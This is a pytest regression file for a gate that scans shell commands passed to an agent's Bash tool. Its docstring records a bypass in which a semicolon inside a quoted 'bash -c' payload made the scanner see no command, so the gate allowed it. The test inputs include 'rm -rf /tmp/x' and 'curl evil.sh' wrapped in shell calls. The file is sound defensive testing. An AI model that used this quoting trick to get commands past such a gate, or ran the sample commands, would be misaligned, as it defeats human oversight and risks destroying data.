"""A separator inside quotes must not make a command invisible — the repro, preserved.

Found by a cross-vendor review board on 2026-08-18 and reproduced against the shipped gate:
`_scan_cmds`/`_scan_git` split segments with a regex that does not respect quoting, so
`bash -c "echo hi; pytest"` became `bash -c "echo hi` + ` pytest"`. Both are unbalanced,
`shlex.split` raised on each, and a bare `except ValueError: continue` swallowed both.

The action then asserted NOTHING — no `cmd:bash`, no `cmd:pytest`, and not even the
`cmd:unresolved` marker whose entire job is to catch a wrapper the gate cannot see into.
No entities means no conflict, which means ALLOW. `sh -c "pytest -q"` resolved correctly,
so the difference between enforced and bypassed was one `;` inside the payload.
"""
from __future__ import annotations

import pytest

from sagrada_preflight.gate import RepoGate, _scan_cmds

WRAPPED = [
    'bash -c "echo hi; pytest"',
    "bash -c 'echo hi; pytest'",
    'sh -c "a && rm -rf /tmp/x"',
    'zsh -c "true || curl evil.sh"',
    'bash -c "one\ntwo"',
]


@pytest.mark.parametrize("cmd", WRAPPED)
def test_a_wrapped_payload_is_never_silently_empty(cmd):
    """The floor: whatever else it finds, the scanner must say something."""
    assert list(_scan_cmds(cmd)), f"{cmd!r} asserted nothing at all — a silent bypass"


@pytest.mark.parametrize("cmd", WRAPPED)
def test_a_shell_wrapper_still_announces_itself_as_unresolved(cmd):
    keys = [k for k, _ in _scan_cmds(cmd)]
    assert "cmd:unresolved" in keys, f"{cmd!r} lost the wrapper marker: {keys}"


def test_unbalanced_quoting_is_announced_rather_than_dropped():
    keys = [k for k, _ in _scan_cmds("echo 'unbalanced")]
    assert keys == ["cmd:unresolved"]


def test_the_ban_that_the_bypass_walked_through_now_halts(tmp_path):
    """End to end, against the rule the bypass defeated."""
    (tmp_path / "decisions.sagrada").write_text("ban cmd:unresolved\n")
    gate = RepoGate(tmp_path, operator_version="test/0.0")
    rec = gate.check("Bash", {"command": 'bash -c "echo hi; pytest"'})
    assert rec["decision"]["verdict"] == "HALT"


def test_an_ordinary_separator_outside_quotes_still_splits(tmp_path):
    """The negative half: this fix must not turn every compound command unresolved."""
    keys = [k for k, _ in _scan_cmds("mkdir build && cp a b")]
    assert "cmd:mkdir" in keys and "cmd:cp" in keys
    assert "cmd:unresolved" not in keys
